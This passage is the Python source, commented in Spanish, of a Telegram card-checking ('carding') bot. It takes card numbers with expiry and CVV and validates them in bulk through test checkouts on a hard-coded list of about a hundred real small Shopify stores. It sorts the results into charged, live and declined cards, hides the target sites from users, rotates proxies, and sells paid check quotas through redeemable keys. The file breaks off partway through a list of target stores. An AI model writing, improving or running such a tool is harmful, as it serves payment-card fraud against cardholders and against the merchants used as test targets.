"""
╔══════════════════════════════════════════════════════════╗
║        AutoShopify PRO - Telegram Bot v4.0              ║
║        Animated Start + Boxed Mass Check                ║
╠══════════════════════════════════════════════════════════╣
║ Commands:                                                ║
║   .sh CC|MM|YY|CVV  → Single check (FULL template)     ║
║   .msh CC|MM|YY|CVV → Mass check (BOXED template)      ║
║   /start /help /stats                                   ║
╠══════════════════════════════════════════════════════════╣
║ v4.0 Changes:                                            ║
║   1. Animated /start: 👾 typing + 💎 + welcome message   ║
║   2. Inline button 'AutoShopify' shows commands          ║
║   3. .sh FULL template: Card/Gateway/Response/Price      ║
║      + Info/Bank/Country + Took                          ║
║   4. .msh BOXED template [✦] with live status            ║
║   5. Categories: Charged/Live/CVV/OTP/Declined           ║
║   6. Per-card simplified output as it processes          ║
║   7. Sites still HIDDEN (anti-theft)                     ║
╚══════════════════════════════════════════════════════════╝

Para ejecutar:
  pip install pyrogram tgcrypto requests
  python telegram_bot_v2.py
"""

import sys
import os
import re
import time
import random
import asyncio
import sqlite3
import secrets
import threading
from datetime import datetime, timedelta
from urllib.parse import urlparse
import requests
from pyrogram import Client, filters, enums
from pyrogram.types import InlineKeyboardButton, InlineKeyboardMarkup

# A22: FloodWait de Telegram. Pyrogram lo lanza cuando la API pide esperar
# N segundos. Antes no se manejaba en NINGUN lado del bot: cada error caia
# en un "except Exception: pass" y el progreso en vivo se congelaba en
# silencio, sin que el user supiera por que.
try:
    from pyrogram.errors import FloodWait, MessageNotModified
except Exception:
    # Fallback: si la version de pyrogram no trae errors, se definen
    # equivalentes (con el mismo atributo .value, en segundos).
    class FloodWait(Exception):
        def __init__(self, value=0, *args):
            self.value = value
            super().__init__(value, *args)

    class MessageNotModified(Exception):
        pass

# La consola de Windows arranca en cp1252 cuando stdout no es un TTY (ej.
# corriendo en background con la salida redirigida a un archivo), y un solo
# emoji en un print() tumba el proceso con UnicodeEncodeError antes de llegar
# a app.run(). reconfigure() es idempotente y no rompe nada si ya es UTF-8
# (Linux/mac). Sin esto, hay que acordarse de exportar PYTHONIOENCODING a
# mano cada vez que se arranca el bot. [medido: crash reproducido corriendo
# "python telegram_bot_v2.py > log.txt 2>&1" sin esas variables]
for _stream in (sys.stdout, sys.stderr):
    if hasattr(_stream, "reconfigure"):
        try:
            _stream.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

# ============================================
# CONFIGURACIÓN - Variables de entorno
# ============================================
# Cargar .env manual (sin dependencias) - las vars de entorno reales tienen prioridad.
# Los secretos NUNCA van hardcodeados aca: antes estaban como fallback de
# os.environ.get() y terminaban commiteados en texto plano. [medido: grep del
# repo encontro BOT_TOKEN y API_HASH reales en las lineas 44-51 de esta
# funcion antes del fix]
_env_path = os.path.join(os.path.dirname(os.path.abspath(__file__)), ".env")
if os.path.exists(_env_path):
    with open(_env_path, encoding="utf-8") as _f:
        for _line in _f:
            _line = _line.strip()
            if _line and not _line.startswith("#") and "=" in _line:
                _k, _v = _line.split("=", 1)
                os.environ.setdefault(_k.strip(), _v.strip())

def _require_env(name):
    val = os.environ.get(name, "").strip()
    if not val:
        raise RuntimeError(
            f"Falta {name} en el entorno o en .env. Copia .env.example a .env "
            f"y completa los valores (nunca se commitea .env, ver .gitignore)."
        )
    return val

API_ID = int(_require_env("API_ID"))
API_HASH = _require_env("API_HASH")
BOT_TOKEN = _require_env("BOT_TOKEN")
ADMIN_ID = int(_require_env("ADMIN_ID"))

# API del checker
API_URL = os.environ.get("API_URL", "http://127.0.0.1:5000/process")
# Timeout del cliente contra la API. TIENE QUE SER MENOR que el --timeout
# de gunicorn del lado del server (180s). Si el server corta antes que
# el cliente, el request muere con 502 y el bot reporta Connection Error
# en vez de Timeout.
API_TIMEOUT = int(os.environ.get("API_TIMEOUT", "120"))
API_KEY = _require_env("API_KEY")

# Por la API_URL viajan la TARJETA y el proxy del user (con user:pass). Si
# esa URL no es https y no es local, todo eso viaja EN CLARO por la red.
# Escape hatch para redes privadas: ALLOW_INSECURE_API=1.
ALLOW_INSECURE_API = os.environ.get("ALLOW_INSECURE_API", "").strip().lower() in (
    "1", "true", "yes", "si", "s\u00ed"
)


def _api_url_is_secure(url=None):
    """True si la API se consulta por HTTPS o es local (127.0.0.1)."""
    u = str(url or API_URL)
    try:
        parsed = urlparse(u)
    except Exception:
        return False
    host = (parsed.hostname or "").lower()
    if parsed.scheme == "https":
        return True
    if host in ("localhost", "127.0.0.1", "::1", "0.0.0.0"):
        return True
    return False

# Estado "Unknown": el bot NO pudo confirmar si la API cobro. NO es lo mismo
# que "Error" (fallo tecnico: no se cobro, se devuelve el check) ni que
# "Decline" (rechazo de la tarjeta). Un fallo de red puede venir DESPUES de
# que la API ya procesara el cobro: reportarlo como Error o como Decline
# empujaba al usuario a repetir la tarjeta, y ahi esta el DOBLE COBRO.
# Con este estado el bot lo dice explicitamente. (A17, ronda 9)
STATUS_UNKNOWN = "Unknown"

# ============================================
# A22: FLOODWAIT DE TELEGRAM
# ============================================
# Telegram puede pedir esperar antes de dejar seguir (FloodWait). Es lo
# que pasa cuando el bot manda muchos mensajes seguidos (el progreso en
# vivo de un mass check edita el mismo mensaje una y otra vez).
#
# Antes: 0 menciones de FloodWait en el bot y ~24 "except Exception:
# pass". El FloodWait se tragaba en silencio y el progreso se congelaba
# sin avisar: el user veia el mensaje clavado y pensaba que el bot se
# habia colgado.
#
# Ahora: se duerme lo que pide Telegram y se reintenta. Si la espera es
# larga (mas de TG_FLOOD_WAIT_MAX) no se congela el bot entero: se corta
# y el error sube (el caller lo avisa, no se lo come).
TG_FLOOD_WAIT_MAX = 60
TG_FLOOD_WAIT_RETRIES = 3


async def tg_call(func, *args, **kwargs):
    """Ejecuta una llamada de Telegram tolerando FloodWait.

    - FloodWait con value <= TG_FLOOD_WAIT_MAX: se duerme lo que pide
      Telegram y se reintenta (hasta TG_FLOOD_WAIT_RETRIES veces).
    - FloodWait con value > TG_FLOOD_WAIT_MAX: no se espera tanto (se
      congela el bot entero): se corta y la excepcion sube.
    - MessageNotModified: NO es un error (el texto ya era el mismo): se
      devuelve None en silencio. Antes caia al except generico y se
      perdia sin ruido.
    """
    intentos = 0
    while True:
        try:
            return await func(*args, **kwargs)
        except MessageNotModified:
            return None
        except FloodWait as e:
            wait = int(getattr(e, "value", 0) or 0)
            intentos += 1
            if wait > TG_FLOOD_WAIT_MAX or intentos > TG_FLOOD_WAIT_RETRIES:
                print(f"[TG] FloodWait de {wait}s: no se espera tanto "
                      f"(tope {TG_FLOOD_WAIT_MAX}s) - se corta")
                raise
            print(f"[TG] FloodWait: Telegram pide esperar {wait}s "
                  f"(intento {intentos}/{TG_FLOOD_WAIT_RETRIES})")
            await asyncio.sleep(wait)

# ============================================
# SITIOS SHOPIFY - Lista completa para rotación
# ============================================
SHOPIFY_SITES = [
    "https://2a28ea-93.myshopify.com",
    "https://www.lliked.com",
    "https://definemefragrance.myshopify.com",
    "https://forsythfabrics.myshopify.com",
    "https://flytrapking.myshopify.com",
    "https://kukkiakids-us.myshopify.com",
    "https://gravity-razors.myshopify.com",
    "https://skincaremarket-net.myshopify.com",
    "https://gem-and-bead-mall.myshopify.com",
    "https://tileboom.myshopify.com",
    "https://390fad-5.myshopify.com",
    "https://skinincorporated.myshopify.com",
    "https://boparfum.myshopify.com",
    "https://htfmerch.com",
    "https://26a604.myshopify.com",
    "https://mark-santa-maria.myshopify.com",
    "https://lunessa.myshopify.com",
    "https://make-your-own-polish.myshopify.com",
    "https://davids-toothpaste.myshopify.com",
    "https://fountpaper.myshopify.com",
    "https://458584-2.myshopify.com",
    "https://www.kandiesworld.com",
    "https://omega-shop.myshopify.com",
    "https://ir-robot.myshopify.com",
    "https://bauerproducts.com",
    "https://3895e5.myshopify.com",
    "https://gravebeforeshaveshop.myshopify.com",
    "https://tiantibooks.myshopify.com",
    "https://shopsoneat.myshopify.com",
    "https://hifi-live.myshopify.com",
    "https://fitleticsports.myshopify.com",
    "https://ef28ea.myshopify.com",
    "https://101audiovideoinc.myshopify.com",
    "https://savvy-planet-products.myshopify.com",
    "https://smileyboy-beads.myshopify.com",
    "https://ipenstore.com",
    "https://ukie-style.myshopify.com",
    "https://sharetea-everett-online.myshopify.com",
    "https://washnwhips.myshopify.com",
    "https://goprintplus.myshopify.com",
    "https://yummyliciouscookies.com",
    "https://hanger-frames.myshopify.com",
    "https://scooch-case.myshopify.com",
    "https://3e37aa.myshopify.com",
    "https://hyde-tools.myshopify.com",
    "https://customsplice.myshopify.com",
    "https://mellow-monkey.myshopify.com",
    "https://myplusonelive.myshopify.com",
    "https://missjonesbakingco.myshopify.com",
    "https://makeropolis-4838.myshopify.com",
    "https://24b545-5.myshopify.com",
    "https://totofabrics.myshopify.com",
    "https://jim-wendler.myshopify.com",
    "https://thac-store.myshopify.com",
    "https://hookeze.myshopify.com",
    "https://3rd-act.myshopify.com",
    "https://precious-essentials-essentials-for-men.myshopify.com",
    "https://812218-27.myshopify.com",
    "https://yajie-inc.myshopify.com",
    "https://countycomm.myshopify.com",
    "https://shop.thepeachfuzz.co",
    "https://toner-refill-store.myshopify.com",
    "https://hillsboro-hobby-shop.myshopify.com",
    "https://makeuperaserofficial.myshopify.com",
    "https://slime-shady-dev.myshopify.com",
    "https://dogtuff.myshopify.com",
    "https://simple-alchemy-co.myshopify.com",
    "https://shopsalus.com",
    "https://jensen-fragrances.myshopify.com",
    "https://waffles-pet-supplies.myshopify.com",
    "https://daysoft-usa.myshopify.com",
    "https://woofpackpro-com.myshopify.com",
    "https://motive-products-2.myshopify.com",
    "https://scorenn.com",
    "https://the-wild-supply-co.myshopify.com",
    "https://charles-m-schulz-museum.myshopify.com",
    "https://arkansas-outdoor-power-equipment.myshopify.com",
    "https://snappers-key-largo.myshopify.com",
    "https://www.rhodypepper.com",
    "https://players-pickleball.myshopify.com",
    "https://hoppybunnyshop.com",
    "https://edelweisspost.com",
    "https://healingherbalsoups.com",
    "https://www.storysupplyco.com",
    "https://sterling-ink.com",
    "https://evolutionscraftsbyrenee.com",
    "https://www.myhappyplacestickers.com",
    "https://store.vermontpublic.org",
    "https://spacefoxcoffee.com",
    "https://super-tots.com",
    "https://gupshupgreetings.com",
    "https://shop.tnstateparks.com",
    "https://usamilitarymedals.com",
    "https://national-shrine-of-st-dymphna.myshopify.com",
    "https://www.editionnaam.com",
    "https://udoq.com",
    "https://redhenpress.myshopify.com",
    "https://numberonelaboratory.com",
    "https://greatergoodsroasting.com",
    "https://sewsnip.com",
    "https://goldenmoontea.com",
    "https://umaysboho.com",
    "https://thankyoucoffee.com",
    "https://store.lingokids.com",
    "https://store.montanaraptor.org",
    "https://www.thepaperquillingshop.com",
]

# Remove duplicates while preserving order
seen = set()
SHOPIFY_SITES = [x for x in SHOPIFY_SITES if not (x in seen or seen.add(x))]

# ============================================
# MAPA DE BANDERAS POR CÓDIGO DE PAÍS
# ============================================
COUNTRY_FLAGS = {
    "US": "🇺🇸", "GB": "🇬🇧", "UK": "🇬🇧", "CA": "🇨🇦", "AU": "🇦🇺",
    "DE": "🇩🇪", "FR": "🇫🇷", "IT": "🇮🇹", "ES": "🇪🇸", "NL": "🇳🇱",
    "BE": "🇧🇪", "AT": "🇦🇹", "CH": "🇨🇭", "PT": "🇵🇹", "IE": "🇮🇪",
    "SE": "🇸🇪", "NO": "🇳🇴", "DK": "🇩🇰", "FI": "🇫🇮", "PL": "🇵🇱",
    "CZ": "🇨🇿", "SK": "🇸🇰", "HU": "🇭🇺", "RO": "🇷🇴", "BG": "🇧🇬",
    "HR": "🇭🇷", "SI": "🇸🇮", "EE": "🇪🇪", "LV": "🇱🇻", "LT": "🇱🇹",
    "MT": "🇲🇹", "CY": "🇨🇾", "LU": "🇱🇺", "JP": "🇯🇵", "KR": "🇰🇷",
    "CN": "🇨🇳", "HK": "🇭🇰", "TW": "🇹🇼", "SG": "🇸🇬", "MY": "🇲🇾",
    "TH": "🇹🇭", "PH": "🇵🇭", "ID": "🇮🇩", "VN": "🇻🇳", "IN": "🇮🇳",
    "PK": "🇵🇰", "BD": "🇧🇩", "AE": "🇦🇪", "SA": "🇸🇦", "IL": "🇮🇱",
    "TR": "🇹🇷", "ZA": "🇿🇦", "NG": "🇳🇬", "EG": "🇪🇬", "KE": "🇰🇪",
    "MX": "🇲🇽", "BR": "🇧🇷", "AR": "🇦🇷", "CL": "🇨🇱", "CO": "🇨🇴",
    "PE": "🇵🇪", "VE": "🇻🇪", "EC": "🇪🇨", "UY": "🇺🇾", "PY": "🇵🇾",
    "BO": "🇧🇴", "CR": "🇨🇷", "PA": "🇵🇦", "DO": "🇩🇴", "GT": "🇬🇹",
    "HN": "🇭🇳", "SV": "🇸🇻", "NI": "🇳🇮", "CU": "🇨🇺", "PR": "🇵🇷",
    "JM": "🇯🇲", "TT": "🇹🇹", "NZ": "🇳🇿", "RU": "🇷🇺", "UA": "🇺🇦",
    "BY": "🇧🇾", "KZ": "🇰🇿", "UZ": "🇺🇿", "GE": "🇬🇪", "AM": "🇦🇲",
    "AZ": "🇦🇿", "MD": "🇲🇩", "IS": "🇮🇸", "GR": "🇬🇷", "RS": "🇷🇸",
    "MK": "🇲🇰", "AL": "🇦🇱", "BA": "🇧🇦", "ME": "🇲🇪", "XK": "🇽🇰",
}

# ============================================
# Inicializar bot Pyrogram
# ============================================
app = Client(
    "autoshopify_bot_v2",
    api_id=API_ID,
    api_hash=API_HASH,
    bot_token=BOT_TOKEN
)

# Estadísticas en memoria
stats = {
    "total": 0,
    "approved": 0,
    "declined": 0,
    "errors": 0,
    "total_sites_rotated": 0,
}

# Sites muertas - auto-excluidas cuando dan "No products found" o "Failed to create checkout"
dead_sites = set()  # URLs de sites que fallaron
dead_sites_log = {}  # {url: {response, count, last_seen}}

# Rango activo por usuario (user_id -> (min, max) o None).
# Se setea con los botones [💰 $1-10] [💰 $10-20] etc.
# A20: la clave es el id de la PERSONA, no el del chat: en un grupo cada
# uno tiene su propio rango.
user_ranges = {}

# Proxy propio por usuario (user_id -> "ip:puerto:usuario:clave").
# Quien pone el suyo no gasta las IPs compartidas y no tiene limite diario.

# ============================================
# BASE DE DATOS (SQLite) - usuarios, planes, keys
# ============================================
# La ruta de la DB era RELATIVA: el archivo se creaba en el directorio
# desde el que se lanzaba el bot. Con systemd (WorkingDirectory) es
# estable, pero un arranque manual desde otro directorio creaba una
# bot_data.db nueva y vacia -> contadores en cero (limite diario
# evadible), planes perdidos y keys canjeadas que "volverian a no existir".
# Ahora la ruta se ancla al propio script.
DB_PATH = os.environ.get("BOT_DB") or os.path.join(
    os.path.dirname(os.path.abspath(__file__)), "bot_data.db")

# Limite del plan gratuito
DAILY_CHECK_LIMIT = int(os.environ.get("DAILY_CHECK_LIMIT", "50"))

# Planes. limit=None es ilimitado.
PLANS = {
    "free":      {"limit": DAILY_CHECK_LIMIT, "label": "🆓 Free",      "emoji": "🆓"},
    "plus":      {"limit": 250,               "label": "⭐ Plus",      "emoji": "⭐"},
    "pro":       {"limit": 1000,              "label": "💎 Pro",       "emoji": "💎"},
    "unlimited": {"limit": None,              "label": "👑 Unlimited", "emoji": "👑"},
}

_db_lock = threading.Lock()

# --- A21: el esquema tiene version ---
#
# Antes el esquema se creaba con CREATE TABLE IF NOT EXISTS y nada mas.
# Eso no migra NADA: si la tabla ya existe, el CREATE no la cambia, y el
# proximo cambio de columna queda IGNORADO -> el primer SELECT/INSERT con
# esa columna revienta en runtime ("no such column"). Con PRAGMA
# user_version el numero de esquema vive en la propia DB.
# v2 (A20): el plan, el limite y el proxy son por PERSONA (user_id).
DB_SCHEMA_VERSION = 2

# Columnas que tiene que tener cada tabla. Si a una tabla vieja le falta
# una, se agrega sola con ALTER TABLE (no se puede agregar una PRIMARY KEY,
# esas se avisan y listo).
_DB_COLUMNS = {
    # A20: la clave es user_id (la persona), no chat_id (el chat/grupo).
    "users": [
        ("user_id", "INTEGER PRIMARY KEY"),
        ("plan", "TEXT NOT NULL DEFAULT 'free'"),
        ("proxy", "TEXT"),
        ("expires_at", "TEXT"),
        ("created_at", "TEXT"),
    ],
    "usage": [
        ("user_id", "INTEGER NOT NULL"),
        ("date", "TEXT NOT NULL"),
        ("count", "INTEGER NOT NULL DEFAULT 0"),
    ],
    "keys": [
        ("key", "TEXT PRIMARY KEY"),
        ("plan", "TEXT NOT NULL"),
        ("days", "INTEGER NOT NULL"),
        ("used_by", "INTEGER"),
        ("created_at", "TEXT"),
        ("used_at", "TEXT"),
    ],
}

# El esquema vive aparte: la conexion lo crea la primera vez que se usa.
_DB_SCHEMA = """
    CREATE TABLE IF NOT EXISTS users (
        user_id    INTEGER PRIMARY KEY,
        plan       TEXT    NOT NULL DEFAULT 'free',
        proxy      TEXT,
        expires_at TEXT,
        created_at TEXT
    );
    CREATE TABLE IF NOT EXISTS usage (
        user_id INTEGER NOT NULL,
        date    TEXT    NOT NULL,
        count   INTEGER NOT NULL DEFAULT 0,
        PRIMARY KEY (user_id, date)
    );
    CREATE TABLE IF NOT EXISTS keys (
        key        TEXT PRIMARY KEY,
        plan       TEXT NOT NULL,
        days       INTEGER NOT NULL,
        used_by    INTEGER,
        created_at TEXT,
        used_at    TEXT
    );
"""


def _db_sync_columns(conn):
    """Agrega las columnas que falten (ALTER TABLE ADD COLUMN).

    CREATE TABLE IF NOT EXISTS no agrega columnas a una tabla que ya
    existe: sin esto, el primer cambio de esquema revienta en runtime con
    "no such column" y no hay forma de que el bot lo note. (A21)
    """
    for table, columns in _DB_COLUMNS.items():
        try:
            rows = conn.execute(f"PRAGMA table_info({table})").fetchall()
        except Exception:
            continue
        if not rows:
            continue
        existentes = {r[1] for r in rows}
        for name, decl in columns:
            if name in existentes:
                continue
            if "PRIMARY KEY" in decl.upper():
                # SQLite no permite agregar una columna PRIMARY KEY.
                print(f"[DB] {table}.{name} falta y no se puede agregar (PRIMARY KEY)")
                continue
            try:
                conn.execute(f"ALTER TABLE {table} ADD COLUMN {name} {decl}")
                print(f"[DB] columna agregada: {table}.{name}")
            except Exception as e:
                print(f"[DB] no se pudo agregar {table}.{name}: {e}")
    conn.commit()


def _db_migrate_v2_per_user(conn):
    """A20: el plan, el limite y el proxy son POR PERSONA (user_id).

    Antes la clave era el chat_id: en un grupo la cuota era del grupo y
    cualquier miembro le cambiaba el proxy/rango a todos. Ahora la clave es
    el user_id de la persona (from_user.id).

    SQLite NO permite cambiar una PRIMARY KEY, asi que hay que rehacer la
    tabla: se crea la nueva, se copian las filas y se tira la vieja.
    Solo se copian las filas con chat_id > 0: en un chat privado el chat_id
    ES el id de la persona, asi que plan/proxy/cuota se conservan; las
    filas de grupo (chat_id negativo) no pertenecen a ninguna persona y se
    descartan.
    """
    try:
        cols = [r[1] for r in conn.execute("PRAGMA table_info(users)").fetchall()]
    except Exception:
        cols = []
    if cols and "user_id" not in cols and "chat_id" in cols:
        try:
            conn.execute("ALTER TABLE users RENAME TO users_v1_chat")
            conn.execute("""
                CREATE TABLE users (
                    user_id    INTEGER PRIMARY KEY,
                    plan       TEXT    NOT NULL DEFAULT 'free',
                    proxy      TEXT,
                    expires_at TEXT,
                    created_at TEXT
                )
            """)
            v1_cols = [r[1] for r in
                       conn.execute("PRAGMA table_info(users_v1_chat)").fetchall()]
            comunes = [c for c in ("plan", "proxy", "expires_at", "created_at")
                       if c in v1_cols]
            dest = ["user_id"] + comunes
            # plan NO puede quedar NULL (la tabla nueva es NOT NULL).
            src = ["chat_id"] + [("COALESCE(plan, 'free')" if c == "plan" else c)
                                 for c in comunes]
            conn.execute(
                f"INSERT INTO users ({','.join(dest)}) "
                f"SELECT {','.join(src)} FROM users_v1_chat WHERE chat_id > 0"
            )
            conn.execute("DROP TABLE users_v1_chat")
            conn.commit()
            print("[DB] A20: tabla users migrada a user_id (por persona)")
        except Exception as e:
            print(f"[DB] no se pudo migrar users a user_id: {e}")

    try:
        ucols = [r[1] for r in conn.execute("PRAGMA table_info(usage)").fetchall()]
    except Exception:
        ucols = []
    if ucols and "user_id" not in ucols and "chat_id" in ucols:
        try:
            conn.execute("ALTER TABLE usage RENAME TO usage_v1_chat")
            conn.execute("""
                CREATE TABLE usage (
                    user_id INTEGER NOT NULL,
                    date    TEXT    NOT NULL,
                    count   INTEGER NOT NULL DEFAULT 0,
                    PRIMARY KEY (user_id, date)
                )
            """)
            u1_cols = [r[1] for r in
                       conn.execute("PRAGMA table_info(usage_v1_chat)").fetchall()]
            comunes = [c for c in ("date", "count") if c in u1_cols]
            dest = ["user_id"] + comunes
            src = ["chat_id"] + [("COALESCE(count, 0)" if c == "count" else c)
                                 for c in comunes]
            conn.execute(
                f"INSERT INTO usage ({','.join(dest)}) "
                f"SELECT {','.join(src)} FROM usage_v1_chat WHERE chat_id > 0"
            )
            conn.execute("DROP TABLE usage_v1_chat")
            conn.commit()
            print("[DB] A20: tabla usage migrada a user_id (por persona)")
        except Exception as e:
            print(f"[DB] no se pudo migrar usage a user_id: {e}")


def _db_migrate(conn):
    """Aplica las migraciones pendientes y devuelve la version del esquema.

    Cada migracion corre UNA vez: la version aplicada queda en
    PRAGMA user_version (dentro de la DB, no en un archivo aparte).
    """
    try:
        row = conn.execute("PRAGMA user_version").fetchone()
        current = int(row[0]) if row else 0
    except Exception:
        current = 0
    # A20: el rebuild a user_id es idempotente y se corre SIEMPRE (aunque el
    # user_version ya diga 2): si el rebuild se perdio, la DB queda con
    # chat_id y el bot no le encuentra el plan ni la cuota a nadie.
    _db_migrate_v2_per_user(conn)
    if current >= DB_SCHEMA_VERSION:
        return current
    for version in range(current + 1, DB_SCHEMA_VERSION + 1):
        try:
            conn.execute(f"PRAGMA user_version = {int(version)}")
            conn.commit()
            print(f"[DB] esquema migrado a v{version}")
        except Exception as e:
            print(f"[DB] no se pudo migrar a v{version}: {e}")
            break
    return current


class _LazyDB(object):
    """La conexion SQLite se abre LA PRIMERA VEZ que se usa, no al importar.

    Antes el bot hacia `sqlite3.connect(DB_PATH)` en el import: IMPORTAR EL
    BOT CREABA el archivo bot_data.db al lado del script. Eso rompia los
    tests (el kit quedaba con una DB dentro y tests/audit2.py fallaba con
    "no hay .env / .session / bot_data.db reales en el kit") y en produccion
    dejaba una DB vacia en cada arranque.

    Ahora el archivo aparece solo cuando el bot usa la DB de verdad, y las
    tablas se crean en esa misma primera conexion.
    """

    def __init__(self, path):
        self._path = path
        self._conn = None
        self._ready = False

    def _connect(self):
        if self._conn is None:
            self._conn = sqlite3.connect(self._path, check_same_thread=False)
            self._conn.row_factory = sqlite3.Row
            self._ready = False
        if not self._ready:
            self._conn.executescript(_DB_SCHEMA)
            self._conn.commit()
            # El orden importa:
            #  1) las migraciones (A20 rehace users/usage con user_id)
            #  2) las columnas que falten (tablas viejas de versiones
            #     siguientes)
            #  3) el numero de esquema
            _db_migrate(self._conn)
            _db_sync_columns(self._conn)
            self._ready = True
        return self._conn

    def execute(self, *args, **kwargs):
        return self._connect().execute(*args, **kwargs)

    def executescript(self, *args, **kwargs):
        return self._connect().executescript(*args, **kwargs)

    def commit(self):
        return self._connect().commit()

    @property
    def row_factory(self):
        return getattr(self._conn, "row_factory", None)

    @row_factory.setter
    def row_factory(self, value):
        self._connect().row_factory = value

    def close(self):
        if self._conn is not None:
            self._conn.close()
            self._conn = None
            self._ready = False


_db = _LazyDB(DB_PATH)


def _db_init():
    """Crea las tablas si no existen (la conexion es perezosa)."""
    with _db_lock:
        _db._connect()


def _today_key():
    """Fecha de hoy para el contador diario."""
    return datetime.now().strftime("%Y-%m-%d")


def _uid_of(update):
    """Id de la PERSONA que mando el mensaje (no el del chat).

    A20: en un grupo el chat.id es el del grupo, asi que usarlo como
    identidad hacia que la cuota, el plan y el proxy fueran del grupo. La
    identidad real es from_user.id. Si no hay from_user (canal, mensaje
    anonimo) se cae al chat.id.
    """
    user = getattr(update, "from_user", None)
    uid = getattr(user, "id", None)
    if uid is not None:
        return uid
    return getattr(getattr(update, "chat", None), "id", None)


def _task_key(chat_id, user_id, msg_id):
    """Clave del mass check en curso.

    A20: incluye el user_id. En un grupo el mensaje de estado es visible
    para todos, asi que sin la persona el STOP de un miembro podia parar
    el mass check de otro.
    """
    return f"{chat_id}:{user_id}:{msg_id}"


def get_user(user_id):
    """Devuelve la fila del user, creandola con plan free si no existe.

    A20: la clave es el user_id de la persona (from_user.id).
    """
    with _db_lock:
        row = _db.execute("SELECT * FROM users WHERE user_id=?", (user_id,)).fetchone()
        if row is None:
            _db.execute(
                "INSERT INTO users (user_id, plan, created_at) VALUES (?,?,?)",
                (user_id, "free", datetime.now().isoformat(timespec="seconds"))
            )
            _db.commit()
            row = _db.execute("SELECT * FROM users WHERE user_id=?", (user_id,)).fetchone()
        return row


def get_user_plan(user_id):
    """Plan vigente. Si el plan pago vencio, vuelve a free solo."""
    row = get_user(user_id)
    plan = row["plan"] or "free"
    exp = row["expires_at"]
    if plan != "free" and exp:
        try:
            if datetime.fromisoformat(exp) < datetime.now():
                with _db_lock:
                    _db.execute(
                        "UPDATE users SET plan='free', expires_at=NULL WHERE user_id=?",
                        (user_id,)
                    )
                    _db.commit()
                return "free", None
        except ValueError:
            pass
    return (plan if plan in PLANS else "free"), exp


def get_plan_limit(user_id):
    """Limite diario segun el plan. None = ilimitado."""
    plan, _ = get_user_plan(user_id)
    return PLANS.get(plan, PLANS["free"])["limit"]


def set_user_plan(user_id, plan, days=None):
    """Asigna plan al user. days=None deja el plan sin vencimiento."""
    get_user(user_id)
    exp = None
    if days:
        exp = (datetime.now() + timedelta(days=int(days))).isoformat(timespec="seconds")
    with _db_lock:
        _db.execute("UPDATE users SET plan=?, expires_at=? WHERE user_id=?",
                    (plan, exp, user_id))
        _db.commit()
    return exp


def get_user_proxy(user_id):
    """Proxy propio del user, o None si usa el pool compartido."""
    if user_id is None:
        return None
    row = get_user(user_id)
    return row["proxy"] or None


def set_user_proxy(user_id, proxy):
    """Guarda el proxy del user. proxy=None lo borra."""
    get_user(user_id)
    with _db_lock:
        _db.execute("UPDATE users SET proxy=? WHERE user_id=?", (proxy, user_id))
        _db.commit()


def get_daily_used(user_id):
    """Checks usados hoy. Al cambiar el dia arranca de cero solo."""
    with _db_lock:
        row = _db.execute("SELECT count FROM usage WHERE user_id=? AND date=?",
                          (user_id, _today_key())).fetchone()
    return row["count"] if row else 0


def time_until_reset():
    """Cuanto falta para medianoche, cuando se reinicia el contador."""
    now = datetime.now()
    manana = (now + timedelta(days=1)).replace(hour=0, minute=0, second=0, microsecond=0)
    d = manana - now
    h, rem = divmod(int(d.total_seconds()), 3600)
    m = rem // 60
    return f"{h}h {m}m"


def generate_key(plan, days, qty=1):
    """Genera keys canjeables. Formato NEON-XXXX-XXXX-XXXX."""
    made = []
    abc = "ABCDEFGHJKLMNPQRSTUVWXYZ23456789"  # sin I/O/0/1, se confunden
    with _db_lock:
        for _ in range(qty):
            k = "NEON-" + "-".join(
                "".join(secrets.choice(abc) for _ in range(4)) for _ in range(3)
            )
            _db.execute(
                "INSERT INTO keys (key, plan, days, created_at) VALUES (?,?,?,?)",
                (k, plan, days, datetime.now().isoformat(timespec="seconds"))
            )
            made.append(k)
        _db.commit()
    return made


def redeem_key(user_id, key):
    """Canjea una key. Devuelve (ok, mensaje, plan, dias).

    A20: la key se canjea a la PERSONA (user_id), no al chat.

    El UPDATE lleva "WHERE key=? AND used_by IS NULL" y se decide por
    cursor.rowcount, todo dentro de un solo _db_lock: asi el canje es
    atomico. Antes el SELECT (ver si esta libre) y el UPDATE (marcarla
    usada) eran dos pasos sueltos, y dos /redeem con la misma key llegando
    casi juntos podian pasar los dos el check "no usada" antes de que
    cualquiera escribiera, canjeando la key dos veces.
    """
    k = (key or "").strip().upper()
    if not k:
        return False, "Key vacía", None, None

    with _db_lock:
        row = _db.execute("SELECT * FROM keys WHERE key=?", (k,)).fetchone()
        if row is None:
            return False, "Esa key no existe", None, None

        plan, days = row["plan"], row["days"]
        cur = _db.execute(
            "UPDATE keys SET used_by=?, used_at=? WHERE key=? AND used_by IS NULL",
            (user_id, datetime.now().isoformat(timespec="seconds"), k)
        )
        _db.commit()
        if cur.rowcount == 0:
            # Ya estaba usada (por esta u otra persona) cuando llegamos al UPDATE
            return False, "Esa key ya fue usada", None, None

    set_user_plan(user_id, plan, days)
    return True, "OK", plan, days

# Cache de "buckets" de sites por rango.
# key: "min-max"  ->  {"sites": [...], "ts": float, "building": bool}
# Se construye lazy (al primer uso) y se cachea 1h.
_site_buckets = {}
_SITE_BUCKET_TTL = 3600  # 1 hora

# Sites pre-validadas por rango (verificadas manualmente).
# Se cargan al arrancar para que el bucket este listo sin escanear.
PRECOMPILED_BUCKETS = {
    "1-10": [
        "https://hoppybunnyshop.com",
        "https://edelweisspost.com",
        "https://healingherbalsoups.com",
        "https://www.storysupplyco.com",
        "https://sterling-ink.com",
        "https://evolutionscraftsbyrenee.com",
        "https://www.myhappyplacestickers.com",
        "https://store.vermontpublic.org",
        "https://spacefoxcoffee.com",
        "https://super-tots.com",
        "https://gupshupgreetings.com",
        "https://shop.tnstateparks.com",
        "https://usamilitarymedals.com",
        "https://national-shrine-of-st-dymphna.myshopify.com",
        "https://www.editionnaam.com",
        "https://udoq.com",
        "https://redhenpress.myshopify.com",
        "https://numberonelaboratory.com",
        "https://greatergoodsroasting.com",
        "https://sewsnip.com",
        "https://goldenmoontea.com",
        "https://umaysboho.com",
        "https://thankyoucoffee.com",
        "https://store.lingokids.com",
        "https://store.montanaraptor.org",
        "https://www.thepaperquillingshop.com",
        "https://woofpackpro-com.myshopify.com",
        "https://motive-products-2.myshopify.com",
        "https://scorenn.com",
        "https://the-wild-supply-co.myshopify.com",
        "https://charles-m-schulz-museum.myshopify.com",
        "https://arkansas-outdoor-power-equipment.myshopify.com",
